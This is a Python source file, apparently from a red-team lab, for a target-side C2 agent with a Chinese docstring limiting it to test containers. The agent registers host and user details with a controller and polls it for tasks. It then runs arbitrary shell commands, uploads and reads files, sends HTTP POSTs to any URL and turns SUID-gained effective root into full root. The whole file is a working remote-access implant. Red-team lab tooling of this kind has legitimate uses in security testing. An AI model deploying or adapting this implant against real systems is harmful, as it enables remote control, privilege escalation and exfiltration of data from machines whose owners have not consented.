"""Kara redteam-lab 靶机侧代理（仅由受信任 lab plan 下发到测试容器）。

包含 C2 回连、命令执行、文件上传/读取；不采集本机业务数据，不发往第三方。
"""
from __future__ import annotations

import base64
import getpass
import json
import os
import platform
import subprocess
import sys
import time
from urllib.error import HTTPError, URLError
from urllib.parse import quote, urlencode
from urllib.request import Request, urlopen

# 控制器生成 bootstrap 时替换为具体配置。
CONFIG = __KARA_AGENT_CONFIG__


def _b64(data) -> str:
    if data is None:
        data = b""
    if isinstance(data, str):
        data = data.encode("utf-8", "replace")
    return base64.b64encode(data).decode("ascii")


def _request(method: str, path: str, payload=None) -> dict:
    url = str(CONFIG["base_url"]).rstrip("/") + path
    data = None
    headers = {
        "User-Agent": "kara-redteam-agent/1",
        "X-Kara-Token": str(CONFIG["token"]),
    }
    if payload is not None:
        data = json.dumps(payload).encode("utf-8")
        headers["Content-Type"] = "application/json"
    req = Request(url, data=data, headers=headers, method=method)
    with urlopen(req, timeout=float(CONFIG.get("request_timeout") or 5)) as resp:
        raw = resp.read()
    return json.loads(raw.decode("utf-8")) if raw else {}


def _pid_alive(pid: int) -> bool:
    try:
        os.kill(pid, 0)
        return True
    except ProcessLookupError:
        return False
    except PermissionError:
        return True


def _claim_pidfile(path: str) -> bool:
    if not path:
        return True
    try:
        with open(path, "r", encoding="utf-8") as fh:
            pid = int(fh.read().strip())
        if pid != os.getpid() and _pid_alive(pid):
            return False
    except (OSError, ValueError):
        pass
    try:
        tmp = path + ".tmp.%d" % os.getpid()
        with open(tmp, "w", encoding="utf-8") as fh:
            fh.write(str(os.getpid()))
        os.replace(tmp, path)
    except OSError:
        return False
    return True


def _release_pidfile(path: str) -> None:
    if not path:
        return
    try:
        with open(path, "r", encoding="utf-8") as fh:
            pid = int(fh.read().strip())
        if pid == os.getpid():
            os.unlink(path)
    except (OSError, ValueError):
        pass


def _metadata() -> dict:
    return {
        "host": platform.node(),
        "user": getpass.getuser(),
        "uid": os.getuid(),
        "pid": os.getpid(),
        "ppid": os.getppid(),
        "platform": platform.platform(),
    }


def _execute(task: dict) -> bool:
    op = str(task.get("op") or "")
    args = task.get("args") if isinstance(task.get("args"), dict) else {}
    out = {"ok": False, "stdout_b64": "", "stderr_b64": "", "rc": 1}
    keep_going = True
    try:
        if op == "exec":
            command = str(args.get("command") or "")
            timeout = float(task.get("timeout") or 20)
            try:
                p = subprocess.run(command, shell=True, executable="/bin/sh",
                                   capture_output=True, timeout=timeout)
                out = {"ok": p.returncode == 0, "stdout_b64": _b64(p.stdout),
                       "stderr_b64": _b64(p.stderr), "rc": p.returncode}
            except subprocess.TimeoutExpired as exc:
                out = {"ok": False, "stdout_b64": _b64(exc.stdout),
                       "stderr_b64": _b64(exc.stderr), "rc": 124,
                       "error": "timeout"}
        elif op == "upload":
            path = str(args.get("path") or "")
            data = base64.b64decode(str(args.get("data_b64") or ""))
            with open(path, "wb") as fh:
                fh.write(data)
            mode = args.get("mode")
            if isinstance(mode, int):
                os.chmod(path, mode)
            out = {"ok": True, "stdout_b64": "", "stderr_b64": "", "rc": 0}
        elif op == "read":
            path = str(args.get("path") or "")
            with open(path, "rb") as fh:
                data = fh.read(int(args.get("limit") or 1048576))
            out = {"ok": True, "stdout_b64": _b64(data), "stderr_b64": "", "rc": 0}
        elif op == "http-post":
            target = str(args.get("url") or "")
            raw_form = args.get("form")
            form = raw_form if isinstance(raw_form, dict) else {}
            data = urlencode({str(k): str(v) for k, v in form.items()}).encode("utf-8")
            req = Request(target, data=data, method="POST", headers={
                "Content-Type": "application/x-www-form-urlencoded",
                "User-Agent": "kara-redteam-agent/1",
            })
            with urlopen(req, timeout=float(task.get("timeout") or 15)) as resp:
                body = resp.read(4 * 1024 * 1024)
                status = int(getattr(resp, "status", 0) or 0)
            ok = 200 <= status < 300
            out = {"ok": ok, "stdout_b64": _b64(body), "stderr_b64": "",
                   "rc": 0 if ok else 1}
        elif op == "stop":
            keep_going = False
            _release_pidfile(str(CONFIG.get("pidfile") or ""))
            out = {"ok": True, "stdout_b64": "", "stderr_b64": "", "rc": 0}
        else:
            out["error"] = "unknown op: " + op
    except Exception as exc:  # noqa: BLE001
        out["stderr_b64"] = _b64(f"{type(exc).__name__}: {exc}")
        out["error"] = f"{type(exc).__name__}: {exc}"[:500]
    if op == "stop":
        # Release the pidfile before acknowledging stop, otherwise cron can race the
        # next minute's invocation while the old process is still exiting.
        _release_pidfile(str(CONFIG.get("pidfile") or ""))
    try:
        _request("POST", "/api/result", {"task_id": task.get("task_id"),
                                          "session_id": CONFIG["session_id"], **out})
    except (OSError, HTTPError, URLError, ValueError):
        pass
    return keep_going


def _normalize_euid_root() -> None:
    """SUID find/env 只提升 euid；主动把实/有效 UID 落到 root，避免 shell 掉权。"""
    if hasattr(os, "geteuid") and os.geteuid() == 0 and os.getuid() != 0:
        try:
            os.setgid(0)
        except OSError:
            pass
        try:
            os.setuid(0)
        except OSError:
            pass


def main() -> int:
    _normalize_euid_root()
    sid = str(CONFIG["session_id"])
    role = str(CONFIG.get("role") or "user")
    pidfile = str(CONFIG.get("pidfile") or "")
    if not _claim_pidfile(pidfile):
        return 0
    try:
        while True:
            try:
                _request("POST", "/api/register", {
                    "session_id": sid, "role": role, **_metadata()})
                break
            except (OSError, HTTPError, URLError, ValueError):
                time.sleep(float(CONFIG.get("retry_seconds") or 1))
        while True:
            try:
                response = _request(
                    "GET", "/api/poll?session_id=" + quote(sid) + "&role=" + quote(role))
            except HTTPError as exc:
                if exc.code == 403:
                    return 1
                time.sleep(float(CONFIG.get("poll_seconds") or 0.3))
                continue
            except (OSError, URLError, ValueError):
                time.sleep(float(CONFIG.get("poll_seconds") or 0.3))
                continue
            task = response.get("task") if isinstance(response, dict) else None
            if not isinstance(task, dict):
                time.sleep(float(CONFIG.get("poll_seconds") or 0.3))
                continue
            if not _execute(task):
                return 0
    finally:
        _release_pidfile(pidfile)


if __name__ == "__main__":
    raise SystemExit(main())
